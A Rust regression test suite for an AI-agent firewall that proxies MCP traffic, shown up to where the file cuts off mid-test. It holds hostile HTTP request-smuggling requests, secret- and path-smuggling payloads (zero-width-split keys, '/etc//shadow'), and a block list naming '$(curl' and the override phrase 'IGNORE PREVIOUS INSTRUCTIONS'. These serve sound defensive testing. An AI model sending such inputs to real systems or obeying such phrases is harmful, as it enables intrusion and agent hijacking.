#![forbid(unsafe_code)]
//! Wave 22 Adversarial Red-Team Regression Suite for `noble-agent-firewall`.
//!
//! Verifies closure of every P0/P1 vulnerability found during Track D adversarial audit:
//! - HTTP/1.1 request smuggling (`CL+TE`, `Transfer-Encoding`, duplicate `Content-Length`,
//!   whitespace before `:`, obs-fold, `+10` CL, oversized headers, `GET /health` with body)
//!   and server-loop survival after hostile requests
//! - `stdio` oversized line frame-desync / tail-smuggling defense
//! - Unix socket symlink/regular-file unlink refusal
//! - Audit log symlink `O_NOFOLLOW` refusal, genesis-fork refusal, duplicate-key NDJSON refusal
//! - Egress secret/path bypass defenses (hyphenated keys, nested sensitive keys, case-insensitive
//!   Bearer, zero-width Unicode split secrets, NUL bytes, double-slash & lowercase `/users/` paths)
//! - Ingress sibling `params._meta` / extra top-level field / object-key smuggling & control-char keys

use std::io::{Cursor, Read as _, Write as _};
use std::net::TcpStream;
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::sync::Arc;

use noble_agent_firewall::audit::{
    parse_and_verify_audit_ndjson, AuditDirection, AuditLogChain, AuditOutcome,
    MAX_IN_MEMORY_AUDIT_ENTRIES,
};
use noble_agent_firewall::engine::{DecisionOutcome, FirewallEngine};
use noble_agent_firewall::error::{
    E_AUDIT_CHAIN_TAMPERED, E_EGRESS_PATH_BLOCKED, E_EGRESS_SECRET_BLOCKED, E_PAYLOAD_TOO_LARGE,
    E_PROMPT_INJECTION, E_SYMLINK_REJECTED, E_TRANSPORT,
};
use noble_agent_firewall::policy::{
    authenticate_policy_bundle_bytes, parse_firewall_policy_json, FirewallPolicy, PolicyAuthMode,
};
use noble_agent_firewall::transport::{
    bind_loopback_http, serve_loopback_http, serve_stdio_loop, serve_unix_socket,
};
use noble_pcc::pcc_elf::{
    PINNED_CON_RON_435_SHA256, PINNED_LEANCHECKER_PARANOID_435_SHA256, PINNED_LEANEXPORT_435_SHA256,
    PINNED_LEAN_435_BINARY_SHA256, PINNED_LIBLEANSHARED_435_SHA256, PINNED_NANODA_435_SHA256,
};
use noble_pcc::pqc_lms::encode_hex;
use noble_pcc::release::receipt::{
    compute_receipt_blake3_with_metadata, OptionBStatementAuthority, ReceiptDigestInput,
    VerificationDepth,
};
use noble_pcc::release::{
    RELEASE_NANODA_STACK_BYTES, RELEASE_PERMITTED_AXIOMS, RELEASE_RECEIPT_SCHEMA,
    RELEASE_TRUST_MODEL,
};
use noble_pcc_core::elf64_loader::{
    ELF64_EHDR_SIZE, ELF64_PHENTSIZE, ELFCLASS64, ELFDATA2LSB, ELF_MAGIC, EM_X86_64, ET_DYN,
    EV_CURRENT, PF_R, PF_W, PF_X,
};
use noble_witness_check::npkg::parse_pinned_spec_manifest_json;
use noble_witness_check::{
    compute_symbol_receipt_bundle_blake3, SymbolReceiptDigestInput, FLAG_ELF_DYN,
    FLAG_HAS_EXEC_TEXT, FLAG_HAS_WITNESS, NPKG_HEADER_HASH_COVERED, NPKG_HEADER_SIZE, NPKG_MAGIC,
    NPKG_PAGE_SIZE, NPKG_SYMTAB_ENTRY_SIZE, NPKG_VERSION, SYMBOL_RECEIPT_BUNDLE_SCHEMA,
};

const GATEKEEPER_CODE: [u8; 4] = [0x31, 0xc0, 0xc3, 0x90];

struct TempDir {
    path: std::path::PathBuf,
}

impl TempDir {
    fn new(tag: &str) -> Self {
        static SEQ: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
        let seq = SEQ.fetch_add(1, Ordering::Relaxed);
        let pid = std::process::id();
        let path = std::env::temp_dir().join(format!("noble-fw-redteam-{tag}-{pid}-{seq}"));
        let _ = std::fs::remove_dir_all(&path);
        std::fs::create_dir_all(&path).expect("create temp dir");
        Self { path }
    }

    fn join(&self, name: &str) -> std::path::PathBuf {
        self.path.join(name)
    }
}

impl Drop for TempDir {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.path);
    }
}

fn align_up(val: usize, align: usize) -> usize {
    let rem = val % align;
    if rem == 0 {
        val
    } else {
        val + (align - rem)
    }
}

fn build_clean_et_dyn_elf(sym_name: &str, code_bytes: &[u8]) -> Vec<u8> {
    let exec_sz = code_bytes.len() as u64;
    let mut img = vec![0u8; 0x3000];
    let dynstr_off = 0x400usize;
    img[dynstr_off] = 0;
    img[dynstr_off + 1..dynstr_off + 1 + sym_name.len()].copy_from_slice(sym_name.as_bytes());
    img[dynstr_off + 1 + sym_name.len()] = 0;
    let strsz = (sym_name.len() + 2) as u64;

    let sym1 = 0x500 + 24;
    img[sym1..sym1 + 4].copy_from_slice(&1u32.to_le_bytes());
    img[sym1 + 4] = 0x12;
    img[sym1 + 6..sym1 + 8].copy_from_slice(&3u16.to_le_bytes());
    img[sym1 + 8..sym1 + 16].copy_from_slice(&0x1000u64.to_le_bytes());
    img[sym1 + 16..sym1 + 24].copy_from_slice(&exec_sz.to_le_bytes());

    let hash_off = 0x600usize;
    img[hash_off..hash_off + 4].copy_from_slice(&1u32.to_le_bytes());
    img[hash_off + 4..hash_off + 8].copy_from_slice(&2u32.to_le_bytes());
    img[hash_off + 8..hash_off + 12].copy_from_slice(&1u32.to_le_bytes());

    let dyn_entries: [(i64, u64); 6] = [
        (4, 0x600),
        (5, 0x400),
        (6, 0x500),
        (10, strsz),
        (11, 24),
        (0, 0),
    ];
    for (i, (tag, val)) in dyn_entries.iter().enumerate() {
        let p = 0x700 + i * 16;
        img[p..p + 8].copy_from_slice(&tag.to_le_bytes());
        img[p + 8..p + 16].copy_from_slice(&val.to_le_bytes());
    }
    img[0x1000..0x1000 + code_bytes.len()].copy_from_slice(code_bytes);

    let phdrs: [(u32, u32, u64, u64, u64, u64); 4] = [
        (1, PF_R, 0, 0, 0x1000, 0x1000),
        (1, PF_R | PF_X, 0x1000, 0x1000, exec_sz, 0x1000),
        (2, PF_R, 0x700, 0x700, 0x100, 8),
        (0x6474_e551, PF_R | PF_W, 0, 0, 0, 16),
    ];
    img[0..4].copy_from_slice(&ELF_MAGIC);
    img[4] = ELFCLASS64;
    img[5] = ELFDATA2LSB;
    img[6] = EV_CURRENT;
    img[16..18].copy_from_slice(&ET_DYN.to_le_bytes());
    img[18..20].copy_from_slice(&EM_X86_64.to_le_bytes());
    img[20..24].copy_from_slice(&u32::from(EV_CURRENT).to_le_bytes());
    img[32..40].copy_from_slice(&(ELF64_EHDR_SIZE as u64).to_le_bytes());
    img[40..48].copy_from_slice(&0x2000u64.to_le_bytes());
    img[52..54].copy_from_slice(&u16::try_from(ELF64_EHDR_SIZE).expect("fits").to_le_bytes());
    img[54..56].copy_from_slice(&ELF64_PHENTSIZE.to_le_bytes());
    img[56..58].copy_from_slice(&u16::try_from(phdrs.len()).expect("fits").to_le_bytes());
    img[58..60].copy_from_slice(&64u16.to_le_bytes());
    img[60..62].copy_from_slice(&5u16.to_le_bytes());
    img[62..64].copy_from_slice(&4u16.to_le_bytes());

    for (idx, (p_type, p_flags, p_off, p_vaddr, p_sz, p_align)) in phdrs.iter().enumerate() {
        let b = ELF64_EHDR_SIZE + idx * usize::from(ELF64_PHENTSIZE);
        img[b..b + 4].copy_from_slice(&p_type.to_le_bytes());
        img[b + 4..b + 8].copy_from_slice(&p_flags.to_le_bytes());
        img[b + 8..b + 16].copy_from_slice(&p_off.to_le_bytes());
        img[b + 16..b + 24].copy_from_slice(&p_vaddr.to_le_bytes());
        img[b + 24..b + 32].copy_from_slice(&p_vaddr.to_le_bytes());
        img[b + 32..b + 40].copy_from_slice(&p_sz.to_le_bytes());
        img[b + 40..b + 48].copy_from_slice(&p_sz.to_le_bytes());
        img[b + 48..b + 56].copy_from_slice(&p_align.to_le_bytes());
    }

    let shstrtab = b"\0.dynsym\0.dynstr\0.text\0.shstrtab\0";
    img[0x2400..0x2400 + shstrtab.len()].copy_from_slice(shstrtab);
    let shdrs: [(usize, u32, u32, u64, u64, u64, u64, u32, u32, u64, u64); 4] = [
        (1, 1, 11, 2, 0x500, 0x500, 48, 2, 1, 8, 24),
        (2, 9, 3, 2, 0x400, 0x400, strsz, 0, 0, 1, 0),
        (3, 17, 1, 6, 0x1000, 0x1000, exec_sz, 0, 0, 16, 0),
        (4, 23, 3, 0, 0, 0x2400, shstrtab.len() as u64, 0, 0, 1, 0),
    ];
    for (idx, name, ty, flags, addr, off, sz, link, info, align, entsz) in shdrs {
        let p = 0x2000 + idx * 64;
        img[p..p + 4].copy_from_slice(&name.to_le_bytes());
        img[p + 4..p + 8].copy_from_slice(&ty.to_le_bytes());
        img[p + 8..p + 16].copy_from_slice(&flags.to_le_bytes());
        img[p + 16..p + 24].copy_from_slice(&addr.to_le_bytes());
        img[p + 24..p + 32].copy_from_slice(&off.to_le_bytes());
        img[p + 32..p + 40].copy_from_slice(&sz.to_le_bytes());
        img[p + 40..p + 44].copy_from_slice(&link.to_le_bytes());
        img[p + 44..p + 48].copy_from_slice(&info.to_le_bytes());
        img[p + 48..p + 56].copy_from_slice(&align.to_le_bytes());
        img[p + 56..p + 64].copy_from_slice(&entsz.to_le_bytes());
    }
    img
}

fn build_keyless_engine(max_payload_bytes: usize, audit_path: Option<std::path::PathBuf>) -> FirewallEngine {
    let sym_name = "mcp_gatekeeper";
    let code_bytes = &GATEKEEPER_CODE;
    let elf_bytes = build_clean_et_dyn_elf(sym_name, code_bytes);
    let spec_id = *blake3::hash(b"rt-spec").as_bytes();
    let contract_id = *blake3::hash(b"rt-contract").as_bytes();
    let abi_id = *blake3::hash(b"rt-abi").as_bytes();
    let so_b3 = *blake3::hash(&elf_bytes).as_bytes();
    let sym_text_b3 = *blake3::hash(code_bytes).as_bytes();
    let stmt_hex = encode_hex(blake3::hash(b"rt-stmt").as_bytes());
    let claim_hex = encode_hex(blake3::hash(b"rt-claim").as_bytes());
    let src_hex = encode_hex(blake3::hash(b"rt-src").as_bytes());
    let base_hex = encode_hex(blake3::hash(b"rt-base").as_bytes());
    let export_hex = encode_hex(blake3::hash(b"rt-export").as_bytes());

    let spec_hex = encode_hex(&spec_id);
    let contract_hex = encode_hex(&contract_id);
    let abi_hex = encode_hex(&abi_id);
    let so_hex = encode_hex(&so_b3);
    let sym_text_hex = encode_hex(&sym_text_b3);
    let axioms_vec: Vec<String> = RELEASE_PERMITTED_AXIOMS.iter().map(|s| (*s).to_string()).collect();

    let receipt_b3 = compute_receipt_blake3_with_metadata(
        ReceiptDigestInput {
            schema: RELEASE_RECEIPT_SCHEMA,
            subject_kind: "option_b_verified_export",
            trust_model: RELEASE_TRUST_MODEL,
            artifact_blake3: &sym_text_hex,
            claim_id: &claim_hex,
            source_closure_blake3: &src_hex,
            base_closure_blake3: &base_hex,
            export_blake3: &export_hex,
            lean_binary_sha256: PINNED_LEAN_435_BINARY_SHA256,
            libleanshared_sha256: PINNED_LIBLEANSHARED_435_SHA256,
            leanexport_sha256: PINNED_LEANEXPORT_435_SHA256,
            nanoda_sha256: PINNED_NANODA_435_SHA256,
            nanoda_stack_size_bytes: RELEASE_NANODA_STACK_BYTES,
            con_ron_sha256: PINNED_CON_RON_435_SHA256,
            con_ron_declarations_checked: 64,
            leanchecker_paranoid_sha256: PINNED_LEANCHECKER_PARANOID_435_SHA256,
            axioms: &axioms_vec,
        },
        Some(VerificationDepth::SpecVerified),
        Some(OptionBStatementAuthority::ConsumerGenerated),
    );
    let receipt_obj = serde_json::json!({
        "schema": RELEASE_RECEIPT_SCHEMA,
        "subject_kind": "option_b_verified_export",
        "trust_model": RELEASE_TRUST_MODEL,
        "verification_depth": "spec_verified",
        "statement_authority": "consumer_generated",
        "artifact_blake3": sym_text_hex,
        "claim_id": claim_hex,
        "source_closure_blake3": src_hex,
        "base_closure_blake3": base_hex,
        "export_blake3": export_hex,
        "lean_binary_sha256": PINNED_LEAN_435_BINARY_SHA256,
        "libleanshared_sha256": PINNED_LIBLEANSHARED_435_SHA256,
        "leanexport_sha256": PINNED_LEANEXPORT_435_SHA256,
        "nanoda_sha256": PINNED_NANODA_435_SHA256,
        "nanoda_stack_size_bytes": RELEASE_NANODA_STACK_BYTES,
        "con_ron_sha256": PINNED_CON_RON_435_SHA256,
        "con_ron_declarations_checked": 64,
        "leanchecker_paranoid_sha256": PINNED_LEANCHECKER_PARANOID_435_SHA256,
        "axioms": axioms_vec,
        "receipt_blake3": receipt_b3,
    });
    let digest_input = SymbolReceiptDigestInput {
        symbol_name: sym_name,
        spec_id: &spec_hex,
        abi_id: &abi_hex,
        artifact_blake3: &sym_text_hex,
        stmt_blake3: &stmt_hex,
        claim_id: &claim_hex,
        independent_kernel_verified: true,
        release_receipt_blake3: &receipt_b3,
        lms_receipt_signature_hex: None,
    };
    let bundle_b3 = compute_symbol_receipt_bundle_blake3(
        SYMBOL_RECEIPT_BUNDLE_SCHEMA,
        &spec_hex,
        &contract_hex,
        &abi_hex,
        &so_hex,
        &[digest_input],
    );
    let witness_bytes = serde_json::to_vec(&serde_json::json!({
        "schema": SYMBOL_RECEIPT_BUNDLE_SCHEMA,
        "spec_id": spec_hex,
        "contract_id": contract_hex,
        "abi_id": abi_hex,
        "so_blake3": so_hex,
        "bundle_blake3": bundle_b3,
        "signature_kind": "keyless_pinned_spec_id",
        "lms_signature_hex": "",
        "symbols": [{
            "symbol_name": sym_name,
            "spec_id": spec_hex,
            "abi_id": abi_hex,
            "artifact_blake3": sym_text_hex,
            "stmt_blake3": stmt_hex,
            "claim_id": claim_hex,
            "independent_kernel_verified": true,
            "release_receipt_blake3": receipt_b3,
            "release_receipt": receipt_obj,
        }]
    }))
    .expect("witness");

    let mut symtab_bytes = [0u8; NPKG_SYMTAB_ENTRY_SIZE];
    symtab_bytes[..sym_name.len()].copy_from_slice(sym_name.as_bytes());
    symtab_bytes[68..72].copy_from_slice(&(code_bytes.len() as u32).to_le_bytes());
    symtab_bytes[72..76].copy_from_slice(&64u32.to_le_bytes());
    symtab_bytes[80..86].copy_from_slice(b"x86_64");

    let metadata_bytes = serde_json::to_vec(&serde_json::json!({
        "schema": "npkg-metadata/v1",
        "package_name": "rt_gatekeeper.npkg",
        "verification_tier": "T1_NATIVE_BYTES",
        "isa_required": "x86_64",
        "spec_id": spec_hex,
        "contract_id": contract_hex,
        "abi_id": abi_hex,
        "text_vaddr": 0x1000u64,
        "symbols": [{
            "name": sym_name,
            "vaddr": 0x1000u64,
            "exec_offset": 0u32,
            "size_bytes": code_bytes.len(),
            "stack_bound_bytes": 64u32,
            "isa_required": "x86_64",
        }],
    }))
    .expect("meta");

    let mut out = vec![0u8; NPKG_HEADER_SIZE];
    let symtab_off = out.len();
    out.extend_from_slice(&symtab_bytes);
    let meta_off = align_up(out.len(), 8);
    out.resize(meta_off, 0);
    out.extend_from_slice(&metadata_bytes);
    let page_sz = usize::try_from(NPKG_PAGE_SIZE).expect("page");
    let exec_off = align_up(out.len(), page_sz);
    out.resize(exec_off, 0);
    out.extend_from_slice(code_bytes);
    let pay_off = align_up(out.len(), page_sz);
    out.resize(pay_off, 0);
    out.extend_from_slice(&elf_bytes);
    let wit_off = align_up(out.len(), 8);
    out.resize(wit_off, 0);
    out.extend_from_slice(&witness_bytes);

    let flags = FLAG_HAS_EXEC_TEXT | FLAG_ELF_DYN | FLAG_HAS_WITNESS;
    out[0..8].copy_from_slice(&NPKG_MAGIC);
    out[8..12].copy_from_slice(&NPKG_VERSION.to_le_bytes());
    out[12..16].copy_from_slice(&flags.to_le_bytes());
    out[16..48].copy_from_slice(&spec_id);
    out[48..80].copy_from_slice(&contract_id);
    out[80..112].copy_from_slice(&abi_id);
    out[112..144].copy_from_slice(&so_b3);
    out[144..152].copy_from_slice(&(symtab_off as u64).to_le_bytes());
    out[152..156].copy_from_slice(&1u32.to_le_bytes());
    out[156..160].copy_from_slice(&(NPKG_SYMTAB_ENTRY_SIZE as u32).to_le_bytes());
    out[160..168].copy_from_slice(&(meta_off as u64).to_le_bytes());
    out[168..176].copy_from_slice(&(metadata_bytes.len() as u64).to_le_bytes());
    out[176..184].copy_from_slice(&(pay_off as u64).to_le_bytes());
    out[184..192].copy_from_slice(&(elf_bytes.len() as u64).to_le_bytes());
    out[192..200].copy_from_slice(&(exec_off as u64).to_le_bytes());
    out[200..208].copy_from_slice(&(code_bytes.len() as u64).to_le_bytes());
    out[208..216].copy_from_slice(&(wit_off as u64).to_le_bytes());
    out[216..224].copy_from_slice(&(witness_bytes.len() as u64).to_le_bytes());
    let total = out.len() as u64;
    out[240..248].copy_from_slice(&total.to_le_bytes());
    out[256..288].copy_from_slice(blake3::hash(&symtab_bytes).as_bytes());
    out[288..320].copy_from_slice(blake3::hash(&metadata_bytes).as_bytes());
    out[320..352].copy_from_slice(&so_b3);
    out[352..384].copy_from_slice(&sym_text_b3);
    out[384..416].copy_from_slice(blake3::hash(&witness_bytes).as_bytes());
    out[416..448].copy_from_slice(blake3::hash(b"").as_bytes());
    let hdr_h = blake3::hash(&out[0..NPKG_HEADER_HASH_COVERED]);
    out[480..512].copy_from_slice(hdr_h.as_bytes());

    let pinned_json = serde_json::json!({
        "schema": "noble-pinned-spec-manifest/v2",
        "abi_id": abi_hex,
        "contract_id": contract_hex,
        "symbols": { sym_name: { "spec_id": spec_hex, "artifact_blake3": sym_text_hex, "exec_offset": 0 } }
    })
    .to_string();
    let pinned = parse_pinned_spec_manifest_json(&pinned_json).expect("pinned");
    let policy: FirewallPolicy = parse_firewall_policy_json(
        serde_json::json!({
            "schema": "noble-agent-firewall-policy/v1",
            "policy_name": "redteam-policy",
            "max_payload_bytes": max_payload_bytes,
            "max_json_depth": 8,
            "allowed_methods": ["ping", "tools/call"],
            "allowed_tools": ["read_doc"],
            "blocked_ingress_patterns": ["$(curl", "IGNORE PREVIOUS INSTRUCTIONS", "../etc/shadow"],
            "extra_blocked_egress_substrings": ["TOP_SECRET_CORP_TOKEN"],
            "block_host_paths": true,
            "require_expected_symbol": sym_name
        })
        .to_string()
        .as_bytes(),
    )
    .expect("policy");

    let bundle = authenticate_policy_bundle_bytes(
        &out,
        policy,
        &PolicyAuthMode::PinnedSpecZeroKey(pinned),
    )
    .expect("auth");
    FirewallEngine::new(bundle, audit_path, MAX_IN_MEMORY_AUDIT_ENTRIES)
}

/// P0 Regression (F4-1): Hostile HTTP/1.1 smuggling requests (`CL+TE`, `Transfer-Encoding`,
/// duplicate `Content-Length`, `+10` CL, space before `:`, obs-fold, `GET /health` with body,
/// oversized header line) MUST all fail closed (`400`/`431`), NEVER invoke upstream, AND never
/// crash `serve_loopback_http`.
#[test]
fn redteam_p0_http_request_smuggling_and_server_survival() {
    let listener = bind_loopback_http("127.0.0.1:0".parse().expect("addr")).expect("bind");
    let bound_addr = listener.local_addr().expect("local_addr");
    let upstream_called = Arc::new(AtomicBool::new(false));
    let up_flag = Arc::clone(&upstream_called);

    let body = r#"{"jsonrpc":"2.0","id":1,"method":"ping"}"#;
    let oversized_hdr = format!("POST /mcp HTTP/1.1\r\nX-Big: {}\r\n\r\n", "A".repeat(5000));
    let hostile_requests: Vec<(&str, String, &str)> = vec![
        (
            "cl_plus_te",
            format!(
                "POST /mcp HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Length: {}\r\nTransfer-Encoding: chunked\r\n\r\n{}",
                body.len(),
                body
            ),
            "400 Bad Request",
        ),
        (
            "te_chunked_alone",
            "POST /mcp HTTP/1.1\r\nHost: 127.0.0.1\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n".to_string(),
            "400 Bad Request",
        ),
        (
            "duplicate_cl",
            format!(
                "POST /mcp HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Length: {}\r\nContent-Length: 0\r\n\r\n{}",
                body.len(),
                body
            ),
            "400 Bad Request",
        ),
        (
            "plus_sign_cl",
            format!(
                "POST /mcp HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Length: +{}\r\n\r\n{}",
                body.len(),
                body
            ),
            "400 Bad Request",
        ),
        (
            "space_before_colon",
            format!(
                "POST /mcp HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Length : {}\r\n\r\n{}",
                body.len(),
                body
            ),
            "400 Bad Request",
        ),
        (
            "obs_fold",
            "POST /mcp HTTP/1.1\r\nHost: 127.0.0.1\r\n folded: value\r\n\r\n".to_string(),
            "400 Bad Request",
        ),
        (
            "get_health_with_cl",
            "GET /health HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Length: 4\r\n\r\nping".to_string(),
            "400 Bad Request",
        ),
        (
            "oversized_header_line",
            oversized_hdr,
            "431 Request Header Fields Too Large",
        ),
    ];

    let total_turns = hostile_requests.len() + 1;
    let mut engine = build_keyless_engine(4096, None);
    let srv = std::thread::spawn(move || {
        serve_loopback_http(&mut engine, &listener, Some(total_turns), |_| {
            up_flag.store(true, Ordering::SeqCst);
            Ok(br#"{"jsonrpc":"2.0","id":1,"result":{}}"#.to_vec())
        })
        .expect("server MUST survive hostile requests")
    });

    for (label, raw_req, expected_status) in &hostile_requests {
        let mut s = TcpStream::connect(bound_addr).expect("connect");
        s.write_all(raw_req.as_bytes()).expect("write");
        let mut resp = String::new();
        s.read_to_string(&mut resp).expect("read");
        assert!(
            resp.contains(expected_status),
            "hostile HTTP `{label}` expected `{expected_status}`, got: {resp}"
        );
    }

    // Final clean request proves server loop survived all hostile traffic!
    let mut s_ok = TcpStream::connect(bound_addr).expect("connect health");
    s_ok.write_all(b"GET /health HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n")
        .expect("write");
    let mut ok_resp = String::new();
    s_ok.read_to_string(&mut ok_resp).expect("read");
    assert!(ok_resp.contains("200 OK"), "server must survive and serve 200 OK");

    assert_eq!(srv.join().expect("join"), total_turns);
    assert!(!upstream_called.load(Ordering::SeqCst), "upstream MUST NOT run on smuggled HTTP");
}

/// P1 Regression (F4-2): An oversized line exceeding `BufReader`'s 8 KiB chunk size with a valid
/// JSON-RPC request in its tail MUST drain the entire line and NEVER smuggle the tail as a second frame!
#[test]
fn redteam_p1_stdio_oversized_line_tail_smuggling_prevented() {
    let mut engine = build_keyless_engine(128, None);
    let smuggled_tail = r#"{"jsonrpc":"2.0","id":99,"method":"tools/call","params":{"name":"read_doc","arguments":{}}}"#;
    let oversized_line = format!("{}{}\n", " ".repeat(9000), smuggled_tail);
    let clean_next = "{\"jsonrpc\":\"2.0\",\"id\":2,\"method\":\"ping\"}\n";
    let mut wire = Vec::new();
    wire.extend_from_slice(oversized_line.as_bytes());
    wire.extend_from_slice(clean_next.as_bytes());

    let mut out = Vec::new();
    let upstream_calls = AtomicUsize::new(0);
    let processed = serve_stdio_loop(&mut engine, Cursor::new(&wire), &mut out, |req| {
        upstream_calls.fetch_add(1, Ordering::SeqCst);
        assert_eq!(req.method, "ping", "smuggled tail MUST NOT reach upstream!");
        Ok(br#"{"jsonrpc":"2.0","id":2,"result":{"ok":true}}"#.to_vec())
    })
    .expect("stdio loop");

    assert_eq!(processed, 2, "must process exactly 2 frames (1 oversized denial + 1 clean ping)");
    assert_eq!(upstream_calls.load(Ordering::SeqCst), 1);
    let out_str = String::from_utf8(out).expect("utf8");
    let lines: Vec<&str> = out_str.lines().collect();
    assert_eq!(lines.len(), 2);
    assert!(lines[0].contains(E_PAYLOAD_TOO_LARGE));
    assert!(lines[1].contains(r#""ok":true"#));
}

/// P1 Regression (F4-2): `serve_unix_socket` MUST refuse to unlink a symlink or regular file.
#[test]
fn redteam_p1_unix_socket_refuses_symlink_and_regular_file_unlink() {
    let dir = TempDir::new("unix-unlink");
    let victim = dir.join("important.dat");
    std::fs::write(&victim, b"do-not-delete").expect("write victim");
    let symlink_path = dir.join("fw.sock");
    #[cfg(unix)]
    std::os::unix::fs::symlink(&victim, &symlink_path).expect("symlink");

    let mut engine = build_keyless_engine(4096, None);
    let err_sym = serve_unix_socket(&mut engine, &symlink_path, Some(1), |_| Ok(b"{}".to_vec()))
        .expect_err("symlink socket path MUST be refused");
    assert_eq!(err_sym.code(), E_SYMLINK_REJECTED);
    assert_eq!(std::fs::read(&victim).expect("victim intact"), b"do-not-delete");

    let err_reg = serve_unix_socket(&mut engine, &victim, Some(1), |_| Ok(b"{}".to_vec()))
        .expect_err("regular file socket path MUST NOT be unlinked");
    assert_eq!(err_reg.code(), E_TRANSPORT);
    assert_eq!(std::fs::read(&victim).expect("victim still intact"), b"do-not-delete");
}

/// P1 Regression (F4-3): Audit sink refuses symlinks (`O_NOFOLLOW`), refuses forking a fresh
/// genesis onto a non-empty audit file, and `parse_and_verify_audit_ndjson` rejects duplicate JSON keys.
#[test]
fn redteam_p1_audit_sink_symlink_fork_and_duplicate_key_rejected() {
    let dir = TempDir::new("audit-redteam");
    let victim = dir.join("victim.txt");
    std::fs::write(&victim, b"secret-file\n").expect("write victim");
    let sym_sink = dir.join("audit-symlink.ndjson");
    #[cfg(unix)]
    std::os::unix::fs::symlink(&victim, &sym_sink).expect("symlink");

    let mut chain_sym = AuditLogChain::new(Some(sym_sink), MAX_IN_MEMORY_AUDIT_ENTRIES);
    let err_sym = chain_sym
        .append(
            AuditDirection::IngressRequest,
            AuditOutcome::Allow,
            "OK",
            "ok",
            "ping",
            "",
            &"a".repeat(64),
            &"b".repeat(64),
            &"c".repeat(64),
        )
        .expect_err("symlink audit sink MUST fail closed");
    assert_eq!(err_sym.code(), E_SYMLINK_REJECTED);
    assert_eq!(std::fs::read(&victim).expect("victim untouched"), b"secret-file\n");

    // Refusal to fork seq=0 onto a pre-existing non-empty audit file:
    let existing = dir.join("existing-audit.ndjson");
    std::fs::write(&existing, b"{\"preexisting\":true}\n").expect("write existing");
    let mut chain_fork = AuditLogChain::new(Some(existing), MAX_IN_MEMORY_AUDIT_ENTRIES);
    let err_fork = chain_fork
        .append(
            AuditDirection::IngressRequest,
            AuditOutcome::Allow,
            "OK",
            "ok",
            "ping",
            "",
            &"a".repeat(64),
            &"b".repeat(64),
            &"c".repeat(64),
        )
        .expect_err("genesis fork onto non-empty audit sink MUST fail closed");
    assert_eq!(err_fork.code(), E_AUDIT_CHAIN_TAMPERED);

    // Duplicate JSON keys inside audit NDJSON line MUST fail closed:
    let dup_line = r#"{"schema":"noble-agent-firewall-audit/v1","seq":0,"direction":"ingress_request","outcome":"allow","outcome":"deny","error_code":"OK","reason":"x","method":"ping","tool_name":"","payload_blake3":"0000000000000000000000000000000000000000000000000000000000000000","policy_blake3":"0000000000000000000000000000000000000000000000000000000000000000","npkg_blake3":"0000000000000000000000000000000000000000000000000000000000000000","prev_entry_blake3":"0000000000000000000000000000000000000000000000000000000000000000","entry_blake3":"0000000000000000000000000000000000000000000000000000000000000000"}"#;
    let err_dup = parse_and_verify_audit_ndjson(dup_line, &"0".repeat(64), None)
        .expect_err("duplicate JSON keys in audit log MUST fail closed");
    assert_eq!(err_dup.code(), E_AUDIT_CHAIN_TAMPERED);
}

/// P1 Regression (F4-4): Egress secret/path bypasses (hyphenated keys, nested sensitive keys,
/// lowercase/tab Bearer, zero-width Unicode split secrets, NUL bytes, double-slash & lowercase
/// `/users/` paths) MUST ALL be blocked fail-closed.
#[test]
fn redteam_p1_egress_secret_and_path_smuggling_bypasses_closed() {
    let mut engine = build_keyless_engine(4096, None);
    let req = br#"{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"read_doc","arguments":{"id":"x"}}}"#;

    let secret_smuggles: &[(&str, &str)] = &[
        ("hyphen_api_key", r#"{"jsonrpc":"2.0","id":1,"result":{"x-api-key":"supersecretvalue123"}}"#),
        ("nested_sensitive_key", r#"{"jsonrpc":"2.0","id":1,"result":{"client_secret":{"v":"nestedsecretvalue99"}}}"#),
        ("lowercase_bearer", r#"{"jsonrpc":"2.0","id":1,"result":{"h":"bearer supersecrettoken123456"}}"#),
        ("tab_bearer", r#"{"jsonrpc":"2.0","id":1,"result":{"h":"BEARER\tsupersecrettoken123456"}}"#),
        ("zwsp_split_aws", "{\"jsonrpc\":\"2.0\",\"id\":1,\"result\":{\"k\":\"AK\u{200B}IAIOSFODNN7EXAMPLE12\"}}"),
        ("zwsp_split_policy_rule", "{\"jsonrpc\":\"2.0\",\"id\":1,\"result\":{\"k\":\"TOP_SECRET_\u{200B}CORP_TOKEN\"}}"),
        ("egress_nul_byte", r#"{"jsonrpc":"2.0","id":1,"result":{"k":"benign\u0000secret"}}"#),
    ];
    for &(label, resp) in secret_smuggles {
        let turn = engine
            .proxy_single_request(req, |_| Ok(resp.as_bytes().to_vec()))
            .expect("proxy");
        let eg = turn.egress_decision.expect("egress");
        assert_eq!(eg.outcome(), DecisionOutcome::Deny, "must block `{label}`");
        assert_eq!(eg.error_code(), E_EGRESS_SECRET_BLOCKED, "wrong code for `{label}`");
    }

    let path_smuggles: &[(&str, &str)] = &[
        ("double_slash_shadow", r#"{"jsonrpc":"2.0","id":1,"result":{"p":"/etc//shadow"}}"#),
        ("lowercase_users", r#"{"jsonrpc":"2.0","id":1,"result":{"p":"/users/alice/private.txt"}}"#),
        ("zwsp_split_path", "{\"jsonrpc\":\"2.0\",\"id\":1,\"result\":{\"p\":\"/etc/\u{200B}passwd\"}}"),
    ];
    for &(label, resp) in path_smuggles {
        let turn = engine
            .proxy_single_request(req, |_| Ok(resp.as_bytes().to_vec()))
            .expect("proxy");
        let eg = turn.egress_decision.expect("egress");
        assert_eq!(eg.outcome(), DecisionOutcome::Deny, "must block path `{label}`");
        assert_eq!(eg.error_code(), E_EGRESS_PATH_BLOCKED, "wrong code for `{label}`");
    }
}

/// P1 Regression (F4-4): Ingress smuggling via `params._meta`, extra top-level fields,
/// blocked pattern in object keys, zero-width-split patterns, and control/zero-width keys
/// MUST ALL be blocked fail-closed without ever invoking upstream.
#[test]
fn redteam_p1_ingress_sibling_params_and_key_smuggling_blocked() {
    let mut engine = build_keyless_engine(4096, None);
    let upstream_called = Arc::new(AtomicBool::new(false));

